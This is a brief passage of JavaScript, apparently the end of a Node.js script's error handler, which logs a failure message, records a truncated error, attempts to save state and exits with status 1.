  console.error("FAILED:", e.message);
  result.error = e.message.slice(0, 500);
  try { save(); } catch {}
  process.exit(1);
});
